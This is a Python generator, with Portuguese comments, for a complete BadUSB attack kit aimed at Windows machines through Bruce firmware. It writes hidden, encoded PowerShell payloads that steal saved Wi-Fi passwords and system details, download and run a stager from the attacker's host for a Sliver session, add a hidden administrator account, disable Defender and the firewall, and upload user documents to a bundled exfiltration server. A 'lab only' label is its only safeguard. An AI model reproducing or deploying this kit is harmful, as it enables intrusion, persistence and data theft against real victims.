import base64
import os
import sys

# ─── CORES ────────────────────────────────────────────────────────────────────
RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

def banner():
    print(f"""{CYAN}{BOLD}
  ██╗  ██╗██╗████████╗    ██████╗ ██╗   ██╗
  ██║ ██╔╝██║╚══██╔══╝    ██╔══██╗██║   ██║
  █████╔╝ ██║   ██║       ██████╔╝██║   ██║
  ██╔═██╗ ██║   ██║       ██╔══██╗██║   ██║
  ██║  ██╗██║   ██║       ██████╔╝╚██████╔╝
  ╚═╝  ╚═╝╚═╝   ╚═╝       ╚═════╝  ╚═════╝ 
  {RESET}{YELLOW}  BadUSB Kit Generator — Bruce Firmware
  {RESET}{BLUE}  Lab Controlado | Cardputer ESP32-S3
  {RESET}""")

def info(msg):    print(f"{BLUE}[*]{RESET} {msg}")
def success(msg): print(f"{GREEN}[+]{RESET} {msg}")
def warning(msg): print(f"{YELLOW}[!]{RESET} {msg}")
def error(msg):   print(f"{RED}[✗]{RESET} {msg}")
def divider():    print(f"{CYAN}{'='*55}{RESET}")

# ─── ENCODE POWERSHELL ────────────────────────────────────────────────────────
def encode_ps(script: str) -> str:
    """Encoda PS em Base64 UTF-16LE para -EncodedCommand."""
    return base64.b64encode(script.encode('utf-16-le')).decode('ascii')

# ─── TEMPLATE DUCKY ───────────────────────────────────────────────────────────
def make_ducky(title: str, encoded: str) -> str:
    """Gera DuckyScript com troca automática de layout PT-BR → EN-US."""
    return f"""REM ============================================
REM  {title}
REM  Bruce Firmware | Lab Controlado
REM  Troca automatica de layout PT-BR > EN-US
REM ============================================

DELAY 1500

REM Muda para EN-US (evita erro de layout)
GUI SPACE
DELAY 800

REM Abre Run
GUI r
DELAY 700

REM Executa PowerShell oculto com payload embutido
STRING powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand {encoded}
ENTER

DELAY 500

REM Volta para PT-BR
GUI SPACE
"""

# ─── PAYLOADS ─────────────────────────────────────────────────────────────────

def ps_recon() -> str:
    return r"""
$u = $env:USERNAME
$c = $env:COMPUTERNAME
$os = (Get-WmiObject Win32_OperatingSystem).Caption
$ram = [math]::Round((Get-WmiObject Win32_ComputerSystem).TotalPhysicalMemory / 1GB, 1)

try {
    $geo  = Invoke-RestMethod -Uri 'http://ip-api.com/json' -UseBasicParsing
    $ip   = $geo.query; $lat = $geo.lat; $lon = $geo.lon
    $city = $geo.city;  $ctry = $geo.country
} catch { $ip='N/A';$lat='N/A';$lon='N/A';$city='N/A';$ctry='N/A' }

try { $pw = (Get-LocalUser -Name $u).PasswordLastSet } catch { $pw = 'N/A' }

$wf = @()
netsh wlan show profiles | Select-String 'All User Profile' | ForEach-Object {
    $n = ($_ -split ':')[1].Trim()
    try {
        $k = netsh wlan show profile name=$n key=clear | Select-String 'Key Content'
        $p = if ($k) { ($k -split ':')[1].Trim() } else { 'Sem senha' }
        $wf += "$n`t`t$p"
    } catch { $wf += "$n`t`tErro" }
}

$txt = @"
Hey $u,

Your computer is not very secure.

== Sistema ==
Computador : $c
SO         : $os
RAM        : $ram GB

== Localizacao ==
IP Publico : $ip
Latitude   : $lat
Longitude  : $lon
Cidade     : $city | $ctry

== Seguranca ==
Senha alterada em: $pw

== Redes Wi-Fi ==
Nome`t`t`tSenha
----`t`t`t-----
$($wf -join "`n")
"@

Add-Type -AssemblyName System.Drawing
$bmp = New-Object System.Drawing.Bitmap(820, 560)
$gr  = [System.Drawing.Graphics]::FromImage($bmp)
$gr.FillRectangle([System.Drawing.Brushes]::Black, 0, 0, 820, 560)
$gr.DrawString($txt, (New-Object System.Drawing.Font('Courier New', 11)), [System.Drawing.Brushes]::LimeGreen, 30, 30)
$out = "$([Environment]::GetFolderPath('Desktop'))\recon.bmp"
$bmp.Save($out); $gr.Dispose(); $bmp.Dispose()

Add-Type @'
using System; using System.Runtime.InteropServices;
public class WP { [DllImport("user32.dll",CharSet=CharSet.Auto)] public static extern int SystemParametersInfo(int a,int b,string c,int d); }
'@
[WP]::SystemParametersInfo(20, 0, $out, 3) | Out-Null
"""

def ps_shell(ip: str, http_port: str) -> str:
    return f"""
$url = 'http://{ip}:{http_port}/stager.exe'
$out = \"$env:TEMP\\svc.exe\"
(New-Object Net.WebClient).DownloadFile($url, $out)
Start-Process -FilePath $out -WindowStyle Hidden
"""

def ps_persist(user: str, passwd: str) -> str:
    return f"""
$u = '{user}'
$p = ConvertTo-SecureString '{passwd}' -AsPlainText -Force
try {{ New-LocalUser -Name $u -Password $p -FullName 'Suporte Tecnico' -Description '' -PasswordNeverExpires }} catch {{}}
try {{ Add-LocalGroupMember -Group 'Administrators' -Member $u }} catch {{}}
reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList" /v $u /t REG_DWORD /d 0 /f | Out-Null
"""

def ps_defender() -> str:
    return r"""
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableBlockAtFirstSeen $true
Set-MpPreference -DisableScriptScanning $true
netsh advfirewall set allprofiles state off | Out-Null
"""

def ps_exfil(ip: str, exfil_port: str) -> str:
    return f"""
$server = 'http://{ip}:{exfil_port}'
$paths  = @(
    \"$env:USERPROFILE\\Documents\",
    \"$env:USERPROFILE\\Desktop\",
    \"$env:USERPROFILE\\Downloads\"
)
$exts = '*.txt','*.pdf','*.docx','*.xlsx','*.csv','*.json','*.xml','*.ini','*.cfg'
$files = $paths | ForEach-Object {{ Get-ChildItem -Path $_ -Recurse -Include $exts -ErrorAction SilentlyContinue }} | Select-Object -First 30

foreach ($f in $files) {{
    try {{
        $bytes = [System.IO.File]::ReadAllBytes($f.FullName)
        $b64   = [Convert]::ToBase64String($bytes)
        $body  = "{{\"name\":\"$($f.Name)\",\"path\":\"$($f.FullName)\",\"data\":\"$b64\"}}"
        Invoke-RestMethod -Uri \"$server/upload\" -Method POST -Body $body -ContentType 'application/json' -ErrorAction SilentlyContinue
    }} catch {{}}
}}
"""

# ─── SERVIDOR EXFIL ───────────────────────────────────────────────────────────
EXFIL_SERVER = '''#!/usr/bin/env python3
"""
Servidor de exfiltracao para o BadUSB Kit
Recebe arquivos enviados pelo ps_exfil e salva em ./loot/
"""
import http.server, json, base64, os, datetime

LOOT_DIR = "./loot"
os.makedirs(LOOT_DIR, exist_ok=True)

class ExfilHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print(f"[HTTP] {self.address_string()} → {fmt % args}")

    def do_POST(self):
        if self.path == "/upload":
            length = int(self.headers.get("Content-Length", 0))
            body   = self.rfile.read(length)
            try:
                data  = json.loads(body)
                name  = data.get("name", "unknown")
                b64   = data.get("data", "")
                ts    = datetime.datetime.now().strftime("%H%M%S")
                fname = f"{ts}_{name}"
                fpath = os.path.join(LOOT_DIR, fname)
                with open(fpath, "wb") as f:
                    f.write(base64.b64decode(b64))
                print(f"\\033[92m[+]\\033[0m Arquivo recebido: {fname}")
                self.send_response(200)
            except Exception as e:
                print(f"\\033[91m[!]\\033[0m Erro: {e}")
                self.send_response(500)
            self.end_headers()

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

if __name__ == "__main__":
    PORT = 8080
    print(f"\\033[96m[*]\\033[0m Servidor exfil rodando na porta {PORT}")
    print(f"\\033[96m[*]\\033[0m Arquivos salvos em: {LOOT_DIR}/")
    print("\\033[93m[!]\\033[0m Ctrl+C para parar\\n")
    with http.server.HTTPServer(("", PORT), ExfilHandler) as s:
        s.serve_forever()
'''

# ─── MAIN ─────────────────────────────────────────────────────────────────────
def main():
    banner()

    print(f"{YELLOW}Configure seu kit:{RESET}\n")
    ip          = input(f"  IP do Kali          (ex: 192.168.5.101): ").strip()
    http_port   = input(f"  Porta HTTP stager   (ex: 80):             ").strip() or "80"
    exfil_port  = input(f"  Porta exfil server  (ex: 8080):           ").strip() or "8080"
    persist_user = input(f"  Usuario persistencia (ex: suporte):       ").strip() or "suporte"
    persist_pass = input(f"  Senha persistencia  (ex: Sup0rt3@2024):   ").strip() or "Sup0rt3@2024"

    divider()
    info("Gerando scripts do kit...")
    print()

    # Mapeamento: arquivo → (titulo, payload)
    scripts = {
        "1_recon.txt":    ("Lab Recon - Coleta de Informacoes",     ps_recon()),
        "2_shell.txt":    ("Lab Shell - Reverse Shell via Sliver",   ps_shell(ip, http_port)),
        "3_persist.txt":  ("Lab Persist - Criar Usuario Admin",      ps_persist(persist_user, persist_pass)),
        "4_defender.txt": ("Lab Defender - Desativar Protecoes",     ps_defender()),
        "5_exfil.txt":    ("Lab Exfil - Exfiltracao de Arquivos",    ps_exfil(ip, exfil_port)),
    }

    os.makedirs("kit", exist_ok=True)

    for filename, (title, payload) in scripts.items():
        encoded = encode_ps(payload)
        ducky   = make_ducky(title, encoded)
        path    = os.path.join("kit", filename)
        with open(path, "w") as f:
            f.write(ducky)
        success(f"{filename} gerado ({len(encoded)} chars encoded)")

    # Servidor exfil
    with open("exfil_server.py", "w") as f:
        f.write(EXFIL_SERVER)
    success("exfil_server.py gerado")

    divider()
    print(f"""
{GREEN}{BOLD}  [✓] KIT COMPLETO!{RESET}

{BOLD}  Arquivos gerados em ./kit/{RESET}

  {CYAN}1_recon.txt{RESET}    → Coleta info, Wi-Fi, IP, geoloc → BMP no desktop
  {CYAN}2_shell.txt{RESET}    → Baixa e executa stager.exe → sessao no Sliver
  {CYAN}3_persist.txt{RESET}  → Cria usuario '{persist_user}' como admin oculto
  {CYAN}4_defender.txt{RESET} → Desativa Defender e firewall
  {CYAN}5_exfil.txt{RESET}    → Exfiltra docs/planilhas/configs para ./loot/

{BOLD}  Copie para o SD card:{RESET}
  {YELLOW}SD:/badusb/{RESET} (Bruce firmware)

{BOLD}  Antes de usar o 2_shell.txt:{RESET}
  1. {CYAN}python3 ../bypassP/builder.py -l {ip} -p 443 -hp {http_port} --serve{RESET}
  2. {CYAN}sliver > generate --mtls {ip}:443 --os windows --arch amd64 --format shellcode --skip-symbols --save shellc.bin{RESET}
  3. {CYAN}sliver > mtls -L {ip} -l 443{RESET}

{BOLD}  Antes de usar o 5_exfil.txt:{RESET}
  {CYAN}python3 exfil_server.py{RESET}
  → Arquivos chegam em ./loot/

{CYAN}{'='*55}{RESET}
{RED}  ⚠️  Uso exclusivo em lab controlado!{RESET}
{CYAN}{'='*55}{RESET}
""")

if __name__ == "__main__":
    main()
